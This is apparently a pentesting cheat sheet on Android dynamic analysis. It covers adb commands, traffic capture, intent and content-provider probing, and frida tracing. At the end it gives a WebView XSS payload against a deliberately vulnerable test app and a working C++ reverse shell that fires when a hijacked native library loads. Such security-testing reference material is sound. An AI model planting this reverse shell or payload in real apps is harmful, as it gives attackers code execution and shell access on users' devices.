# Dynamic Analysis

Useful references:

-  [ASRP Playbook](https://asrp.darkwolf.io/intro)

Useful tools:

- [Drozer](https://github.com/WithSecureLabs/drozer)
- [RMS - Runtime Mobile Security](https://github.com/m0bilesecurity/RMS-Runtime-Mobile-Security)
- [Objection](https://github.com/sensepost/objection)
- [House](https://github.com/nccgroup/house)
- [Medusa](https://github.com/Ch0pin/medusa)
- [Binder Trace](https://github.com/foundryzero/binder-trace)

Interesting paths:

| Path                                  | Description               |
| ------------------------------------- | ------------------------- |
| `/data/data/<package>/ databases`     | app databases             |
| `/data/data/<package>/ shared_prefs/` | Shared preferences        |
| `/data/app`                           | APK installed by user     |
| `/system/app`                         | Pre-installed APK files   |
| `/mmt/asec`                           | Encrypted apps / App2SD   |
| `/mmt/emmc`                           | Internal SD Card          |
| `/mmt/adcard`                         | External/Internal SD Card |
| `/mmt/adcard/external_sd`             | External SD Card          |

## Device Info

```shell
# When not specifying any property, it will list every available property 
adb shell getprop [<property>]
```

Interesting properties:

- `ro.product.model`: Device Model
- `ro.product.brand`: Brand
- `ro.product.manufacturer`: Manufacturer
- `ro.build.version.release`: Android Version
- `ro.build.id`: Build ID
- `ro.build.version.sdk`: SDK Version
- `ro.build.date`: Build Date
- `ro.serialno`: Device Serial Number
## Packages Info

Dump package info:

```shell
[adb shell] pm dump <package name>
```

Path to the APK for the specified package:

```shell
[adb shell] pm path <package>
```

List package names:

```shell
[adb shell] pm list packages
```

## Intent Analysis

The following tool collects intents at runtime and allows to explore/filter them:

- [IRIS](https://github.com/Ch0pin/iris)

## Network Traffic Capture

It's possible to intercept packets in real time by using *tcpdump* and *Wireshark*:

```shell
// Start tcpdump and pipe output to a netcat listener
adb shell "tcpdump -s 0 -w - | nc -l -p 4444" 

// Forward the port
adb forward tcp:4444 tcp:4444

// Connect to netcat listner and pipe output to wireshark
nc localhost 4444 | sudo wireshark -k -S -i –
```

Set and unset system proxy:

```shell
[adb shell] settings put global http_proxy <proxy address>:<proxy port>

[adb shell] settings put global http_proxy :0
```

## Activities, Services, Content Providers, Broadcast Receivers

Start Activity by name:

```shell
[adb shell] am start -n com.android.insecurebankv2/.WrongLogin
```

Start Activity by deeplink:

```shell
[adb shell] am start -W "[schema]://[host]/[path][?queryParams]"
```

Start Activity Intent:

```shell
[adb shell] am start|startservice|broadcast <INTENT>[<COMPONENT>]
-a <ACTION> e.g. android.intent.action.VIEW
-c <CATEGORY> e.g. android.intent.category.LAUNCHER
```

Send Broadcast Intent message:

```shell
[adb shell] broadcast -n <COMPONENT> [-a <receivername>] 
```


Reference: [https://developer.android.com/tools/adb#IntentSpec](https://developer.android.com/tools/adb#IntentSpec)

Dump activity info:

```shell
[adb shell] dumpsys activity
<package>/<activity>
```

Get content by content provider:

```shell
// Query content provider data
[adb shell] content query --uri content://uri/to/resources

// Read file content from file content provider
[adb shell] content read --uri content://uri/to/resources
```

Take screenshot:

```shell
[adb shell] screencap -p "/path/to/screenshot.png"
```

Trace all invocations to methods in a package using `frida-trace`:

```shell
frida-trace -U -j 'com.package.!*' -f '<target application package>'
```

## Logging

View devices logs:

```shell
adb logcat [options] [filter]
```


Target a specific app by filtering the Logcat output: 

```shell
adb logcat | grep "$(adb shell ps | grep <package-name> | awk '{print $2}')"
```

## XSS

Exploit web view activity not validating schema:

```shell
adb shell am start -n oversecured.ovaa/.activities.WebViewActivity --es url 'javascript://somehost/%0aalert\(\"mzfr\"\)'
```

## Dynamic Code Injection - Native Library Hijacking

When the application dynamically loads native libraries or dex code, it's possible to abuse other vulnerabilities such as path traversal in order to inject evil code and  achieve code execution:

```java
private final void loadProLibrary() {
        try {
            String abi = Build.SUPPORTED_ABIS[0];
            File libraryFolder = new File(getApplicationContext().getFilesDir(), "somedir/" + abi);
            File libraryFile = new File(libraryFolder, "dynamically_loaded_lib.so");
            System.load(libraryFile.getAbsolutePath());
        } catch (UnsatisfiedLinkError e) {
        ...
        }
    }
...
// Use dynamic loaded code
someDynamicFunction();
```

Following a C++ reverse shell:

```c++
#include <cstdio>
#include <cstdlib>
#include <unistd.h>

#include <sys/socket.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/types.h>

// remote host to "send" shell
#define REMOTE_HOST "127.0.0.1"
#define REMOTE_PORT 9999

// use "__attribute__" to call "reverse_shell" when load library
void __attribute__ ((constructor)) reverse_shell() {
    // create child process with fork
    if (fork() == 0) {
        int rsSocket;

        struct sockaddr_in socketAddr{};

        // configure socket address
        socketAddr.sin_family = AF_INET;
        socketAddr.sin_addr.s_addr = inet_addr(REMOTE_HOST);
        socketAddr.sin_port = htons(REMOTE_PORT);

        // create socket connection
        rsSocket = socket(AF_INET, SOCK_STREAM, 0);
        connect(rsSocket, (struct sockaddr *) &socketAddr, sizeof(socketAddr));

        // redirect std to socket
        dup2(rsSocket, 0); // stdin
        dup2(rsSocket, 1); // stdout
        dup2(rsSocket, 2); // stderr

        // get shell
        execve("/system/bin/sh", nullptr, nullptr);
    }
}
```
